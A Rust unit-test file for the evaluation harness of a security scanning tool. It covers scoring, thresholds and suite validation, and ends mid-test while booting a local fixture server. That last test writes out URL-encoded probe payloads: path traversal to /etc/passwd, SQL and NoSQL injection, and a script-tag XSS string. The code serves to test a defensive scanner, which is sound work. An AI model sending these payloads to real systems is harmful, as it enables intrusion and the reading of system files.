//! Unit tests for evaluation harness.

#![allow(unused_imports)]

use std::collections::BTreeMap;
use std::net::{Ipv4Addr, SocketAddr, TcpStream};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::time::Duration;

use super::checks::*;
use super::fixture::*;
use super::parser::*;
use super::report::*;
use super::runner::*;
use super::scoring::*;
use super::types::*;
use super::*;

fn spec(extra: &str) -> SuiteSpec {
    parse_suite(
        &format!(
            r#"
name = "t"
kind = "qa"
[target]
server = "s.py"
roles = "r.toml"
[[expect]]
id = "a"
rule = "qa.api.bola"
[[expect]]
id = "b"
rule = "qa.api.server_error"
component = "POST /orders"
note = "the 500 on note"
[[expect]]
id = "c"
rule = "qa.api.slow_*"
[[expect]]
id = "d"
rule = "qa.api.optional"
optional = true
[[allow]]
rule = "qa.api.privilege_escalation"
{extra}
"#
        ),
        "test",
    )
    .unwrap()
}

fn obs(rule: &str, comp: &str) -> Observed {
    Observed {
        rules: vec![rule.into()],
        component: comp.into(),
        title: format!("{rule} on {comp}"),
    }
}

#[test]
fn glob_basics() {
    assert!(glob_match("qa.api.bola", "qa.api.bola"));
    assert!(!glob_match("qa.api.bola", "qa.api.bola2"));
    assert!(glob_match("qa.api.*", "qa.api.bola"));
    assert!(glob_match("*", ""));
    assert!(glob_match("a*c*e", "abcde"));
    assert!(!glob_match("a*c*e", "abcd"));
    assert!(glob_match("*.bola", "qa.api.bola"));
    assert!(!glob_match("*.bola", "qa.api.bolas"));
    assert!(glob_match("GET /orders/{id}", "GET /orders/{id}"));
    assert!(!glob_match("a*bc", "ab"));
    assert!(
        !glob_match("ab*ba", "aba"),
        "prefix and suffix may not overlap"
    );
}

#[test]
fn recall_counts_required_only_and_component_must_match() {
    let s = spec("");
    let seen = [
        obs("qa.api.bola", "GET /orders/{id}"),
        obs("qa.api.server_error", "GET /search"), // wrong component for "b"
        obs("qa.api.slow_response", "GET /reports/slow"),
        obs("qa.api.optional", "x"),
    ];
    let r = score_run(&s, 1, "NoGo", &seen, 10, 1.0);
    assert_eq!(r.found, ["a", "c"]);
    assert_eq!(r.missed, ["b"]);
    assert_eq!(r.optional_found, ["d"]);
    assert!((r.recall - 0.667).abs() < 1e-9);
    // the mismatched server_error is unexpected: it matches neither an expect nor an allow
    assert_eq!(r.false_positives, ["qa.api.server_error @ GET /search"]);
}

#[test]
fn allowed_extras_are_not_false_positives() {
    let s = spec("reason = \"role matrix view\"");
    let seen = [
        obs("qa.api.privilege_escalation", "GET /admin/stats"),
        obs("qa.api.surprise", "GET /x"),
    ];
    let r = score_run(&s, 1, "NoGo", &seen, 0, 0.0);
    assert_eq!(r.false_positives, ["qa.api.surprise @ GET /x"]);
    assert_eq!(
        r.allowed_seen,
        ["qa.api.privilege_escalation @ GET /admin/stats: role matrix view"]
    );
    assert_eq!(r.recall, 0.0);
}

#[test]
fn observe_prefix_ignores_other_findings() {
    let mut s = spec("");
    s.observe_prefix = Some("qa.".into());
    let seen = [
        obs("readiness.dockerfile.no_user", "Dockerfile"),
        obs("qa.api.bola", "x"),
    ];
    let r = score_run(&s, 1, "Warn", &seen, 0, 0.0);
    assert!(r.false_positives.is_empty());
    assert_eq!(r.observed.len(), 1);
}

fn gap_spec() -> SuiteSpec {
    parse_suite(
        r#"
name = "g"
kind = "agent"
[target]
server = "s.py"
[[expect]]
id = "found"
rule = "authz"
[[expect]]
id = "gap"
rule = "slow"
known_gap = true
"#,
        "test",
    )
    .unwrap()
}

#[test]
fn known_gaps_are_reported_but_never_counted_in_recall() {
    let s = gap_spec();
    let open = scored(&s, 1, "NO_GO", &[obs("authz", "/admin")]);
    assert_eq!(open.recall, 1.0, "the gap does not lower recall");
    assert_eq!(open.gap_missed, ["gap"]);
    assert!(open.missed.is_empty());
    let r = summarize_suite(&s, 1, vec![open], None);
    assert!(r.passed);
    assert_eq!(r.known_gaps_open, ["gap"]);
    assert!(r.known_gaps_closed.is_empty());

    // once the tool finds it the report says to promote it, in every run
    let closed = |n| scored(&s, n, "NO_GO", &[obs("authz", "/a"), obs("slow", "/b")]);
    let r = summarize_suite(&s, 2, vec![closed(1), closed(2)], None);
    assert_eq!(r.known_gaps_closed, ["gap"]);
    assert!(r.known_gaps_open.is_empty());
    // a gap found in only one of two runs is still open
    let r = summarize_suite(
        &s,
        2,
        vec![
            closed(1),
            score_run(&s, 2, "NO_GO", &[obs("authz", "/a")], 0, 0.0),
        ],
        None,
    );
    assert_eq!(r.known_gaps_open, ["gap"]);
    assert!(r.known_gaps_closed.is_empty());
    // and the markdown names them
    let md = render_markdown(&EvalSummary {
        version: "0".into(),
        started: "now".into(),
        k: 2,
        passed: r.passed,
        suites: vec![r],
        report_json: PathBuf::new(),
        report_md: PathBuf::new(),
    });
    assert!(md.contains("known gaps still open (not counted in recall): gap"));
}

#[test]
fn multi_rule_agent_defect_matches_any_of_its_rules() {
    let s = spec("");
    let o = Observed {
        rules: vec!["status_5xx".into(), "qa.api.bola".into()],
        component: "GET /orders/{id}".into(),
        title: "x".into(),
    };
    let r = score_run(&s, 1, "NO_GO", &[o], 0, 0.0);
    assert_eq!(r.found, ["a"]);
    assert!(r.false_positives.is_empty());
}

fn run(recall: f64, fp: usize, verdict: &str, requests: usize, seconds: f64) -> RunScore {
    RunScore {
        run: 1,
        verdict: verdict.into(),
        recall,
        found: vec![],
        missed: vec![],
        optional_found: vec![],
        optional_missed: vec![],
        gap_found: vec![],
        gap_missed: vec![],
        false_positives: (0..fp).map(|i| format!("fp{i}")).collect(),
        true_positives: 0,
        precision: 1.0,
        allowed_seen: vec![],
        observed: vec![],
        requests,
        seconds,
        cases: BTreeMap::new(),
        inconclusive_rate: None,
        confidence: None,
        blockers: vec![],
        checks: vec![],
    }
}

fn check<'a>(r: &'a SuiteResult, name: &str) -> &'a Check {
    r.checks.iter().find(|c| c.name == name).unwrap()
}

#[test]
fn thresholds_pass_when_every_run_is_good() {
    let s = spec("");
    let r = summarize_suite(
        &s,
        2,
        vec![run(1.0, 1, "NoGo", 100, 5.0), run(0.9, 2, "NoGo", 120, 6.0)],
        None,
    );
    assert!(r.passed, "{:?}", r.checks);
    assert!(r.pass_k && r.verdict_stable);
    assert_eq!(r.false_positives, 2);
    assert_eq!(r.requests, 120);
    assert!((r.recall - 0.95).abs() < 1e-9);
}

#[test]
fn pass_k_fails_when_one_run_is_below_threshold_even_if_the_mean_passes() {
    let s = spec("");
    let r = summarize_suite(
        &s,
        2,
        vec![run(1.0, 0, "NoGo", 1, 1.0), run(0.8, 0, "NoGo", 1, 1.0)],
        None,
    );
    assert!(check(&r, "recall").ok, "mean 0.9 is fine");
    assert!(!check(&r, "pass^k").ok);
    assert!(!r.passed);
}

#[test]
fn false_positives_verdict_and_budgets_each_fail_the_suite() {
    let mut s = spec("");
    s.thresholds.max_requests = Some(100);
    s.thresholds.max_seconds = Some(10.0);
    s.expect_verdict = Some("NoGo".into());

    let fp = summarize_suite(&s, 1, vec![run(1.0, 3, "NoGo", 1, 1.0)], None);
    assert!(!check(&fp, "false positives").ok);

    let unstable = summarize_suite(
        &s,
        2,
        vec![run(1.0, 0, "NoGo", 1, 1.0), run(1.0, 0, "Go", 1, 1.0)],
        None,
    );
    assert!(!check(&unstable, "verdict stable").ok);
    assert!(!check(&unstable, "expected verdict").ok);

    let req = summarize_suite(&s, 1, vec![run(1.0, 0, "NoGo", 101, 1.0)], None);
    assert!(!check(&req, "request budget").ok);

    let slow = summarize_suite(&s, 1, vec![run(1.0, 0, "NoGo", 1, 10.5)], None);
    assert!(!check(&slow, "time budget").ok);

    let ok = summarize_suite(&s, 1, vec![run(1.0, 0, "nogo", 100, 10.0)], None);
    assert!(ok.passed, "{:?}", ok.checks);
}

#[test]
fn an_errored_or_short_suite_never_passes() {
    let s = spec("");
    let r = summarize_suite(
        &s,
        2,
        vec![run(1.0, 0, "NoGo", 1, 1.0)],
        Some("run 2: boom".into()),
    );
    assert!(!r.passed);
    assert!(!r.pass_k);
    assert!(check(&r, "runs completed").detail.contains("boom"));
    let none = summarize_suite(&s, 2, vec![], Some("run 1: boom".into()));
    assert!(!none.passed);
    assert_eq!(none.recall, 0.0);
}

#[test]
fn exit_code_follows_the_overall_result() {
    let s = spec("");
    let ok = summarize_suite(&s, 1, vec![run(1.0, 0, "NoGo", 1, 1.0)], None);
    let bad = summarize_suite(&s, 1, vec![run(0.1, 0, "NoGo", 1, 1.0)], None);
    let mk = |suites: Vec<SuiteResult>| EvalSummary {
        version: "t".into(),
        started: "now".into(),
        k: 1,
        passed: suites.iter().all(|s| s.passed),
        suites,
        report_json: PathBuf::new(),
        report_md: PathBuf::new(),
    };
    assert_eq!(mk(vec![ok.clone()]).exit_code(), 0);
    assert_eq!(mk(vec![ok, bad]).exit_code(), 1);
}

#[test]
fn markdown_lists_suites_and_the_misses() {
    let s = spec("");
    let mut bad = run(0.5, 1, "NoGo", 9, 2.0);
    bad.missed = vec!["b".into()];
    let r = summarize_suite(&s, 1, vec![bad], None);
    let md = render_markdown(&EvalSummary {
        version: "0.0.0".into(),
        started: "now".into(),
        k: 1,
        passed: false,
        suites: vec![r],
        report_json: PathBuf::new(),
        report_md: PathBuf::new(),
    });
    assert!(md.contains("# ReadyHai eval: FAIL"));
    assert!(md.contains("| t | Qa |"));
    assert!(md.contains("run 1 missed: b (the 500 on note)"));
    assert!(md.contains("run 1 false positive: fp0"));
}

#[test]
fn suite_validation_rejects_broken_files() {
    let bad = |t: &str| parse_suite(t, "x").is_err();
    assert!(bad("name = \"t\"\nkind = \"qa\"\n[target]\n")); // no server, no expect
    assert!(bad(
        "name = \"t\"\nkind = \"repo\"\n[target]\n[[expect]]\nid=\"a\"\nrule=\"r\"\n"
    )); // no path
    assert!(bad(
        "name = \"t\"\nkind = \"repo\"\n[target]\npath=\"p\"\n[[expect]]\nid=\"a\"\nrule=\"r\"\n[[expect]]\nid=\"a\"\nrule=\"r\"\n"
    )); // duplicate id
    assert!(bad(
        "name = \"t\"\nkind = \"repo\"\nbogus = 1\n[target]\npath=\"p\"\n[[expect]]\nid=\"a\"\nrule=\"r\"\n"
    )); // unknown key
    assert!(bad(
        "name = \"t\"\nkind = \"repo\"\n[target]\npath=\"p\"\n[thresholds]\nmin_recall = 1.5\n[[expect]]\nid=\"a\"\nrule=\"r\"\n"
    ));
    assert!(bad(
        "name = \"t\"\nkind = \"repo\"\n[target]\npath=\"p\"\n[[expect]]\nid=\"a\"\nrule=\"r\"\noptional=true\nknown_gap=true\n"
    )); // exclusive flags
    assert!(!bad(
        "name = \"t\"\nkind = \"repo\"\n[target]\npath=\"p\"\n[[expect]]\nid=\"a\"\nrule=\"r\"\n"
    ));
}

/// A run that reported `obs` also ran cases; attach the matching evidence so suites that gate on
/// `min_cases` (every agent suite, since the default is 1) see a run that really did work.
fn scored(spec: &SuiteSpec, run_no: usize, verdict: &str, obs: &[Observed]) -> RunScore {
    let statuses: Vec<&str> = obs.iter().map(|_| "PASS").collect();
    score_run(spec, run_no, verdict, obs, 0, 0.0).with_stats(RunStats::from_statuses(
        statuses,
        None,
        vec![],
    ))
}

fn counts(v: &[(&str, usize)]) -> BTreeMap<String, usize> {
    v.iter().map(|(k, n)| (k.to_string(), *n)).collect()
}

#[test]
fn precision_is_true_positives_over_reported_and_allowed_extras_are_out() {
    let s = spec("reason = \"role matrix view\"");
    // 2 expected, 1 unexpected, 1 allowed extra: precision 2 / 3
    let seen = [
        obs("qa.api.bola", "GET /orders/{id}"),
        obs("qa.api.slow_response", "GET /reports/slow"),
        obs("qa.api.surprise", "GET /x"),
        obs("qa.api.privilege_escalation", "GET /admin/stats"),
    ];
    let r = score_run(&s, 1, "NoGo", &seen, 0, 0.0);
    assert_eq!(r.true_positives, 2);
    assert_eq!(r.false_positives.len(), 1);
    assert!((r.precision - 0.667).abs() < 1e-9, "{}", r.precision);
    // all unexpected: precision 0; nothing reported: nothing was wrong, 1.0
    let none = score_run(&s, 1, "NoGo", &[obs("qa.api.surprise", "x")], 0, 0.0);
    assert_eq!(none.precision, 0.0);
    let empty = score_run(&s, 1, "Go", &[], 0, 0.0);
    assert_eq!(empty.precision, 1.0);
    // only allowed extras: no true and no false positive, so still 1.0
    let allowed = score_run(
        &s,
        1,
        "NoGo",
        &[obs("qa.api.privilege_escalation", "x")],
        0,
        0.0,
    );
    assert_eq!((allowed.true_positives, allowed.precision), (0, 1.0));
    // the suite reports the mean and the worst run
    let mut bad = run(1.0, 1, "NoGo", 1, 1.0);
    bad.precision = 0.5;
    let r = summarize_suite(&s, 2, vec![run(1.0, 0, "NoGo", 1, 1.0), bad], None);
    assert!((r.precision - 0.75).abs() < 1e-9);
    assert!((r.precision_min - 0.5).abs() < 1e-9);
}

#[test]
fn inconclusive_rate_counts_executed_applicable_cases_only() {
    // 3 inconclusive of 3 + 2 + 1 + 3 = 9 executed; NOT_APPLICABLE, SKIPPED, BLOCKED are out
    let c = counts(&[
        ("PASS", 3),
        ("WARN", 2),
        ("FAIL", 1),
        ("INCONCLUSIVE", 3),
        ("NOT_APPLICABLE", 7),
        ("SKIPPED", 4),
        ("BLOCKED", 5),
    ]);
    assert!((inconclusive_rate(&c).unwrap() - 1.0 / 3.0).abs() < 1e-9);
    assert_eq!(inconclusive_rate(&counts(&[("PASS", 4)])), Some(0.0));
    assert_eq!(
        inconclusive_rate(&counts(&[("INCONCLUSIVE", 2)])),
        Some(1.0)
    );
    // nothing executed (all blocked / not applicable): no rate, not 0 and not 1
    assert_eq!(
        inconclusive_rate(&counts(&[("BLOCKED", 5), ("NOT_APPLICABLE", 2)])),
        None
    );
    assert_eq!(inconclusive_rate(&BTreeMap::new()), None);
    // statuses are normalised
    let st = RunStats::from_statuses(["pass", "PASS", " Inconclusive "], Some(66), vec![]);
    assert_eq!(st.cases, counts(&[("INCONCLUSIVE", 1), ("PASS", 2)]));
    let sc = run(1.0, 0, "GO", 1, 1.0).with_stats(st);
    assert_eq!(sc.inconclusive_rate, Some(0.333));
    assert_eq!(sc.confidence, Some(66));
}

fn agent_spec(extra: &str) -> SuiteSpec {
    parse_suite(
        &format!(
            r#"
name = "a"
kind = "agent"
{extra}
[target]
server = "s.py"
"#
        ),
        "test",
    )
    .unwrap()
}

/// What a real "clean" counterpart looks like to the parser: no seeded defect to find, so it is
/// held to forbidden verdicts instead of `[[expect]]` rows, and it carries no cases of its own.
fn clean_agent_spec() -> SuiteSpec {
    agent_spec("forbid_verdict = [\"NO_GO\"]")
}

fn with_rate(rate: Option<f64>, cases: &[(&str, usize)], verdict: &str) -> RunScore {
    let mut r = run(1.0, 0, verdict, 1, 1.0);
    r.inconclusive_rate = rate;
    r.cases = counts(cases);
    r
}

#[test]
fn max_inconclusive_rate_gates_the_worst_run_and_is_off_by_default() {
    let mut s = agent_spec("forbid_verdict = [\"NO_GO\"]");
    // unset: no check at all, whatever the runs did
    let off = summarize_suite(
        &s,
        1,
        vec![with_rate(Some(0.9), &[("INCONCLUSIVE", 9)], "GO")],
        None,
    );
    assert!(off.checks.iter().all(|c| c.name != "inconclusive rate"));
    assert!(off.passed, "{:?}", off.checks);
    assert_eq!(off.inconclusive_rate, Some(0.9), "still reported");

    s.thresholds.max_inconclusive_rate = Some(0.25);
    let ok = summarize_suite(
        &s,
        2,
        vec![
            with_rate(Some(0.1), &[("PASS", 9), ("INCONCLUSIVE", 1)], "GO"),
            with_rate(Some(0.25), &[("PASS", 3), ("INCONCLUSIVE", 1)], "GO"),
        ],
        None,
    );
    assert!(check(&ok, "inconclusive rate").ok, "{:?}", ok.checks);
    assert_eq!(ok.inconclusive_rate, Some(0.25));
    // one bad run fails the suite even though the mean would pass
    let bad = summarize_suite(
        &s,
        2,
        vec![
            with_rate(Some(0.0), &[("PASS", 9)], "GO"),
            with_rate(Some(0.4), &[("PASS", 3), ("INCONCLUSIVE", 2)], "GO"),
        ],
        None,
    );
    let c = check(&bad, "inconclusive rate");
    assert!(!c.ok && c.detail.contains("40%") && c.detail.contains("25%"));
    // no executed case in a run: nothing to rate, so it cannot pass the gate
    let none = summarize_suite(
        &s,
        1,
        vec![with_rate(None, &[("BLOCKED", 4)], "NOT_EVALUATED")],
        None,
    );
    let c = check(&none, "inconclusive rate");
    assert!(
        !c.ok && c.detail.contains("no applicable case"),
        "{}",
        c.detail
    );
}

#[test]
fn min_cases_fails_an_agent_suite_that_executed_nothing() {
    // The hole this closes: a clean suite has no [[expect]], so recall is 1.0 by construction, false
    // positives are 0, pass^k and stable_verdict hold on an empty finding set. Everything was green
    // while the agent ran zero cases.
    let s = clean_agent_spec();
    let empty = summarize_suite(&s, 1, vec![run(1.0, 0, "GO", 12, 1.0)], None);
    let c = check(&empty, "cases executed");
    assert!(
        !c.ok,
        "a run with no cases must not pass: {:?}",
        empty.checks
    );
    assert!(c.detail.contains("0 vs >= 1"), "{}", c.detail);
    assert!(!empty.passed, "and the suite must go red with it");

    // one verdicted case satisfies the default floor
    let one = summarize_suite(
        &s,
        1,
        vec![
            run(1.0, 0, "GO", 12, 1.0).with_stats(RunStats::from_statuses(["PASS"], None, vec![])),
        ],
        None,
    );
    assert!(check(&one, "cases executed").ok, "{:?}", one.checks);
    assert!(one.passed, "{:?}", one.checks);

    // a higher floor asks for more than merely having done something
    let mut s = clean_agent_spec();
    s.thresholds.min_cases = 4;
    let three = summarize_suite(
        &s,
        1,
        vec![
            run(1.0, 0, "GO", 12, 1.0).with_stats(RunStats::from_statuses(
                ["PASS", "PASS", "FAIL"],
                None,
                vec![],
            )),
        ],
        None,
    );
    let c = check(&three, "cases executed");
    assert!(!c.ok && c.detail.contains("3 vs >= 4"), "{}", c.detail);

    // the worst run governs: a hollow run cannot hide behind a busy one
    let mixed = summarize_suite(
        &s,
        2,
        vec![
            run(1.0, 0, "GO", 12, 1.0).with_stats(RunStats::from_statuses(
                ["PASS"; 4],
                None,
                vec![],
            )),
            run(1.0, 0, "GO", 12, 1.0).with_stats(RunStats::from_statuses(["PASS"], None, vec![])),
        ],
        None,
    );
    let c = check(&mixed, "cases executed");
    assert!(!c.ok && c.detail.contains("worst run 1"), "{}", c.detail);
}

#[test]
fn min_cases_counts_verdicted_cases_not_skipped_or_blocked_ones() {
    // SKIPPED (a write the dry-run refused), BLOCKED (no request sent) and NOT_APPLICABLE (no
    // surface) are work that reached no verdict, so they cannot lift a run over the floor.
    let s = clean_agent_spec();
    let r = summarize_suite(
        &s,
        1,
        vec![
            run(1.0, 0, "GO", 12, 1.0).with_stats(RunStats::from_statuses(
                ["SKIPPED", "BLOCKED", "NOT_APPLICABLE", "BLOCKED"],
                None,
                vec!["auth_wall".into()],
            )),
        ],
        None,
    );
    let c = check(&r, "cases executed");
    assert!(!c.ok && c.detail.contains("worst run 0"), "{}", c.detail);
    assert_eq!(
        r.inconclusive_rate, None,
        "and it is the same set the rate runs on"
    );

    // min_cases = 0 is the opt-out, for a suite that legitimately may plan nothing
    let mut s = clean_agent_spec();
    s.thresholds.min_cases = 0;
    let off = summarize_suite(&s, 1, vec![run(1.0, 0, "GO", 12, 1.0)], None);
    assert!(
        off.checks.iter().all(|c| c.name != "cases executed"),
        "{:?}",
        off.checks
    );
    assert!(off.passed, "{:?}", off.checks);
}

#[test]
fn min_cases_never_gates_a_qa_or_repo_suite() {
    // Those executors have no cases at all (scoring gives them an empty status map), so a floor on
    // cases would make every qa and repo suite red. The parser refuses the setting instead of
    // letting it read as a guard that does nothing, exactly as it does for max_inconclusive_rate.
    for kind in ["qa", "repo"] {
        let head = format!("name = \"t\"\nkind = \"{kind}\"\n");
        let target = if kind == "qa" {
            "[target]\nserver = \"s.py\"\nroles = \"r.toml\"\n"
        } else {
            "[target]\npath = \"p\"\n"
        };
        let expect = if kind == "qa" {
            "[[expect]]\nid = \"a\"\nrule = \"qa.api.bola\"\n"
        } else {
            "[[expect]]\nid = \"a\"\nrule = \"r\"\n"
        };
        let parse = |extra: &str| parse_suite(&format!("{head}{target}{extra}{expect}"), "test");
        // unset, or set to the default, stays legal: there is nothing to assert
        assert!(parse("").is_ok(), "{kind} without min_cases must parse");
        assert!(
            parse("[thresholds]\nmin_cases = 1\n").is_ok(),
            "{kind} + 1 must parse"
        );
        let e = parse("[thresholds]\nmin_cases = 5\n").unwrap_err();
        // `{:#}` walks anyhow's context chain; `to_string()` yields only the "suite t" frame.
        let msg = format!("{e:#}");
        assert!(
            msg.contains("kind agent"),
            "{kind} + 5 must be rejected, got {msg:?}"
        );
        // and 0, the opt-out, is not something a suite without cases may claim either
        assert!(
            parse("[thresholds]\nmin_cases = 0\n").is_err(),
            "{kind} + 0"
        );
    }
    // an agent suite may floor as it likes, including at 0
    for v in [0, 1, 40] {
        let s = agent_spec(&format!(
            "forbid_verdict = [\"NO_GO\"]\n[thresholds]\nmin_cases = {v}\n"
        ));
        assert_eq!(s.thresholds.min_cases, v);
    }
}

#[test]
fn min_inconclusive_cases_fails_a_run_with_no_honest_abstention() {
    // The hole this closes: `max_inconclusive_rate` is only ever a CEILING, so nothing in the
    // suite vocabulary could demand an INCONCLUSIVE. A guard whose whole job is to answer "not
    // established" (the truncation gates of installment 28) could be deleted wholesale and every
    // shipped eval suite stayed green -- the over-claims-invisible hole the installment-29 survey
    // measured on the three suites those gates could touch (160 captures / 474 requests, zero
    // responses at the read cap; the rest of the corpus is bounded by artifact size). A floor is the minimal new
    // capability that grades those gates end-to-end.
    let s = agent_spec("forbid_verdict = [\"NO_GO\"]\n[thresholds]\nmin_inconclusive_cases = 2\n");
    assert_eq!(s.thresholds.min_inconclusive_cases, Some(2));
    // off by default: no check at all, whatever the runs did
    let off = agent_spec("forbid_verdict = [\"NO_GO\"]");
    assert_eq!(off.thresholds.min_inconclusive_cases, None);
    let off = summarize_suite(
        &off,
        1,
        vec![with_rate(None, &[("INCONCLUSIVE", 5)], "GO")],
        None,
    );
    assert!(off.checks.iter().all(|c| c.name != "inconclusive cases"));
    assert!(off.passed, "{:?}", off.checks);

    // a run that abstains nowhere cannot pass, even though every other check is green
    let over = summarize_suite(
        &s,
        1,
        vec![with_rate(
            Some(0.0),
            &[("PASS", 10), ("FAIL", 1)],
            "NOT_EVALUATED",
        )],
        None,
    );
    let c = check(&over, "inconclusive cases");
    assert!(
        !c.ok,
        "a suite that claims verdicts on everything must not pass a floor: {:?}",
        over.checks
    );
    assert!(c.detail.contains("worst run 0 vs >= 2"), "{}", c.detail);
    assert!(!over.passed, "and the suite goes red with it");

    // the floor counts INCONCLUSIVE statuses only -- passes, failures, skips are none of them
    let nearly = summarize_suite(
        &s,
        1,
        vec![with_rate(
            Some(0.25),
            &[("PASS", 3), ("INCONCLUSIVE", 1), ("SKIPPED", 2)],
            "GO",
        )],
        None,
    );
    let c = check(&nearly, "inconclusive cases");
    assert!(
        !c.ok && c.detail.contains("worst run 1 vs >= 2"),
        "{}",
        c.detail
    );

    // meeting it passes, and the detail lists the per-run counts like every other floor
    let ok = summarize_suite(
        &s,
        2,
        vec![
            with_rate(
                Some(0.2),
                &[("PASS", 4), ("INCONCLUSIVE", 2)],
                "NOT_EVALUATED",
            ),
            with_rate(
                Some(0.3),
                &[("PASS", 7), ("INCONCLUSIVE", 3)],
                "NOT_EVALUATED",
            ),
        ],
        None,
    );
    let c = check(&ok, "inconclusive cases");
    assert!(c.ok, "{:?}", ok.checks);
    assert!(
        c.detail.contains("worst run 2 vs >= 2 (2, 3)"),
        "{}",
        c.detail
    );
    assert!(ok.passed, "{:?}", ok.checks);

    // the worst run governs: one run that over-claims past the gate reddens the suite even
    // though its twin behaved
    let mixed = summarize_suite(
        &s,
        2,
        vec![
            with_rate(
                Some(0.3),
                &[("PASS", 7), ("INCONCLUSIVE", 3)],
                "NOT_EVALUATED",
            ),
            with_rate(Some(0.0), &[("PASS", 9)], "GO"),
        ],
        None,
    );
    let c = check(&mixed, "inconclusive cases");
    assert!(!c.ok && c.detail.contains("worst run 0"), "{}", c.detail);

    // a run with no cases at all counts as 0 abstentions, and 0 cannot clear any floor
    let hollow = summarize_suite(&s, 1, vec![run(1.0, 0, "NOT_EVALUATED", 3, 1.0)], None);
    let c = check(&hollow, "inconclusive cases");
    assert!(!c.ok && c.detail.contains("worst run 0"), "{}", c.detail);
}

#[test]
fn min_inconclusive_cases_never_gates_a_qa_or_repo_suite_and_rejects_zero() {
    // Mirror of the min_cases guard: qa, repo and browser runs produce no case statuses, so a
    // floor on INCONCLUSIVE cases is a guard that cannot fire there -- the parser refuses it
    // instead of letting it read as a green-by-construction guard. And `0` asserts nothing: that
    // is what leaving the field unset already means, so a suite that writes 0 does not mean it,
    // it forgot to pick a number.
    for kind in ["qa", "repo"] {
        let head = format!("name = \"t\"\nkind = \"{kind}\"\n");
        let target = if kind == "qa" {
            "[target]\nserver = \"s.py\"\nroles = \"r.toml\"\n"
        } else {
            "[target]\npath = \"p\"\n"
        };
        let expect = if kind == "qa" {
            "[[expect]]\nid = \"a\"\nrule = \"qa.api.bola\"\n"
        } else {
            "[[expect]]\nid = \"a\"\nrule = \"r\"\n"
        };
        let parse = |extra: &str| parse_suite(&format!("{head}{target}{extra}{expect}"), "test");
        // unset (the serde default) stays legal: there is nothing to assert
        assert!(parse("").is_ok(), "{kind} without the floor must parse");
        let e = parse("[thresholds]\nmin_inconclusive_cases = 1\n").unwrap_err();
        // `{:#}` walks anyhow's context chain; `to_string()` yields only the "suite t" frame.
        let msg = format!("{e:#}");
        assert!(
            msg.contains("kind agent"),
            "{kind} + 1 must be rejected, got {msg:?}"
        );
        let e = parse("[thresholds]\nmin_inconclusive_cases = 0\n").unwrap_err();
        assert!(
            format!("{e:#}").contains("kind agent"),
            "{kind} + 0 must be rejected on kind first"
        );
    }
    // an agent suite may set any floor >= 1 ...
    let s = agent_spec("forbid_verdict = [\"NO_GO\"]\n[thresholds]\nmin_inconclusive_cases = 3\n");
    assert_eq!(s.thresholds.min_inconclusive_cases, Some(3));
    // ... and the parser rejects 0 there too (0 asserts nothing; omit the field)
    let e = parse_suite(
        "name = \"a\"\nkind = \"agent\"\nforbid_verdict = [\"NO_GO\"]\n\
         [thresholds]\nmin_inconclusive_cases = 0\n[target]\nserver = \"s.py\"\n",
        "test",
    )
    .unwrap_err();
    let msg = format!("{e:#}");
    assert!(
        msg.contains(">= 1"),
        "agent + 0 must be rejected with the reason, got {msg:?}"
    );
}

/// The `big-body` pair exists for one property, and prose cannot gate it: the ONLY thing that
/// separates the fixture's two modes is a byte string that lives BEYOND the executor's read cap
/// (`BODY_CAP` in `agent/exec/clients.rs`, 65,536 B). Every graded response body is 70,800 B, so
/// the truncation gates in `oracle::judge` see a cut-off prefix that carries no evidence either
/// way, and the honest verdict on those cases is INCONCLUSIVE. If a fixture edit ever pulled the
/// defect shape inside the cap, the suites would grade a leak the executor never read; if it ever
/// made the modes differ inside the cap, the Inconclusive would no longer be forced by the read
/// limit alone. So boot both modes and pin, byte for byte:
///
/// * every probe shape the baseline planner can emit answers 200 with a 70,800 B body on either
///   `/` or `/search` (the crawler strips query strings, so which path a route lands on is not
///   guaranteed -- both must answer), and unknown paths stay a small 404;
/// * the two modes are byte-identical EVERYWHERE except the traversal answers, and even there the
///   first 66,000 bytes agree -- the first difference sits at offset 66,000, i.e. 464 bytes past
///   the cap, and the `/etc/passwd` row starts at 66,001 (newline-preceded, so the judge's
///   line-anchored traversal signature would match it *if* the body were ever read whole);
/// * clean mode contains `root:` nowhere at all; defect mode contains it exactly once, at 66,001,
///   and nowhere in the first 65,536 bytes;
/// * no leak or traversal signature is readable inside the cap in either mode on any big body,
///   and the XSS echo is escaped so no raw `<script>` exists in the response anywhere.
#[test]
fn big_body_fixture_hides_its_only_defect_past_the_read_cap() {
    let script = crate_root().join("tests/fixtures/big-body/server.py");
    let dir = std::env::temp_dir().join(format!("rh-eval-bigbody-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let c = reqwest::blocking::Client::builder()
        .redirect(reqwest::redirect::Policy::none())
        .timeout(Duration::from_secs(10))
        .build()
        .unwrap();
    const CAP: usize = 65_536; // agent/exec/clients.rs BODY_CAP
    const BODY: usize = 70_800; // every graded body: over the cap, with room past the marker
    const MARKER: &[u8] = b"root:x:0:0:root:/root:/usr/bin/sh";
    const MARKER_AT: usize = 66_001;

    // The queries exactly as the executor sends them: builder.rs re-encodes the planner's
    // form-shaped payload through `query_pairs_mut`, so `%` reaches the wire as `%25`.
    let trav = "file=..%252f..%252f..%252fetc%252fpasswd&path=%252e%252e%252f%252e%252e%252fetc%252fpasswd";
    let sql = "q=%27%20OR%20%271%27%3D%271%27%20--";
    let nosql = "filter%5B%24ne%5D=null&search%5B%24gt%5D=";
    let xss = "q=%22%3E%3Cscript%3Ealert(1)%3C%2Fscript%3E";
    // (name, path, may the modes differ on this row?)
    let rows: Vec<(&str, String, bool)> = vec![
        ("index", "/".into(), false),
        ("health", "/health".into(), false),
        ("plain", "/search?q=doc".into(), false),
        ("trav_search", format!("/search?{trav}"), true),
        ("trav_root", format!("/?{trav}"), true),
        ("sql", format!("/search?{sql}"), false),
        ("nosql", format!("/search?{nosql}"), false),
        ("xss", format!("/search?{xss}"), false),
        ("xss_root", format!("/?{xss}"), false),
        ("long_q", format!("/search?q={}", "A".repeat(4000)), false),
        ("missing", "/nope".into(), false),
    ];

    let mut got: [std::collections::BTreeMap<String, (u16, Vec<u8>)>; 2] = Default::default();
    for (ix, clean) in [false, true].iter().enumerate() {
        let mode = if *clean { "clean" } else { "defect" };
        let args = if *clean {
            vec!["--clean".to_string()]
        } else {
            vec![]
        };
        let log = dir.join(format!("req-{clean}.log"));
        let Some(fx) = start_fixture(&script, &log, &args) else {
            let _ = std::fs::remove_dir_all(&dir);
            return; // no python3 on this machine: skipping is allowed, starting-but-dead is not
        };
        let u = fx.url();
